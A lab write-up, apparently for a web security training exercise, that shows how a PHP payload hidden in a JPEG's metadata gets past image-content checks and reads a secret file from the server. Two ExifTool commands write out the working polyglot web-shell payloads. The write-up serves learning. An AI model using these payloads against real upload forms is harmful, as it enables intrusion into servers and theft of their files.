# Remote Code Execution via Polyglot Web Shell Upload

## Objectives

To solve the lab, upload a basic PHP web shell and use it to retrieve the contents of `/home/carlos/secret`. Submit the retrieved secret using the button provided in the lab banner.

The lab provides the following credentials for logging in to your account:

```text
Username: wiener
Password: peter
```

## Background

This lab contains a vulnerable image upload function. Although the application checks the contents of uploaded files to verify that they are genuine images, it is still possible to upload and execute server-side code.

The objective is to create a **polyglot file**: a file that retains a valid image structure while also containing PHP code that can be executed by the server.

## Tools Used

- Burp Suite
- Chrome
- ExifTool

## Methodology

I started by accessing the application and logging in to Wiener's account.

Before attempting to upload a PHP script directly, I wanted to understand how the application validated uploaded images. Since I knew the application checked file contents, I decided to use a genuine image and embed PHP code in its metadata.

I downloaded a normal image and used ExifTool to inspect its metadata.

![](media/File_Upl6/img1.jpg)

### Embedding PHP Code in Image Metadata

After inspecting the image metadata, I used ExifTool to insert a PHP payload into the image's `Comment` metadata field and save the output with a `.php` extension.

The payload was designed to read the contents of `/home/carlos/secret` and return them in the HTTP response.

```bash
exiftool -Comment='<?php echo file_get_contents("/home/carlos/secret"); ?>' ~/Downloads/img_new.jpg -o ~/Downloads/exploit_new.php
```

The `-Comment` option writes the PHP code into the image's comment metadata, while `-o` specifies the output file. By using a `.php` extension for the output, the file could potentially be interpreted as PHP when requested from a location where the server executes PHP scripts.

Importantly, the output retains the original JPEG image data, including its JPEG signature bytes (`FF D8 FF E0`). This allows the file to retain its image characteristics while also carrying the PHP payload in its metadata.

![](media/File_Upl6/img2.jpg)

### Uploading the Polyglot File

With the file prepared, I uploaded `exploit_new.php` through the application's image upload functionality.

The application accepted the upload successfully.

![](media/File_Upl6/img3.jpg)

### Triggering the PHP Execution

I refreshed the page to trigger a `GET` request for the uploaded file.

![](media/File_Upl6/img4.jpg)

The response showed that the image had been processed, but the output was difficult to interpret because the image data and the result of the PHP execution were mixed together.

I needed a way to identify exactly where the secret began and ended in the response.

### Adding Markers to the Output

To make the output easier to inspect, I modified the PHP payload to include `START` before the contents of the secret file and `END` after it.

I used ExifTool again to update the image's comment metadata:

```bash
exiftool -Comment='<?php echo "START" . file_get_contents("/home/carlos/secret") . "END"; ?>' ~/Downloads/img_new.jpg -o ~/Downloads/exploit_new.php
```

These markers would make it easier to isolate the secret from the rest of the response.

![](media/File_Upl6/img5.jpg)

I then uploaded the modified file again.

![](media/File_Upl6/img6.jpg)

After reloading the page, I inspected the response once more.

![](media/File_Upl6/img7.jpg)

This time, the output contained the `START` and `END` markers surrounding the contents of `/home/carlos/secret`. This confirmed that the PHP code embedded in the image metadata had been executed successfully.

### Submitting the Secret

I extracted the secret from between the two markers and submitted it using the button provided in the lab banner.

![](media/File_Upl6/img8.jpg)

The lab was successfully completed.

## Results

- Created the polyglot file containing valid JPEG image data and embedded PHP code.
- Used ExifTool to insert the PHP payload into the image's comment metadata.
- Successfully uploaded the file despite the application's image-content validation.
- Triggered server-side PHP execution through a request to the uploaded file.
- Retrieved the contents of `/home/carlos/secret`.
- Successfully submitted the secret and completed the lab.

## Reflection

This lab demonstrated that validating an uploaded file's contents does not necessarily make the upload functionality secure.

I learned how a polyglot file can satisfy an application's image validation checks while carrying code that may be executed by the server. 

Another important lesson was the value of examining the complete HTTP response. Initially, the output was difficult to interpret because the image data and the result of the PHP execution appeared together. Adding `START` and `END` markers made it much easier to identify and extract the secret.

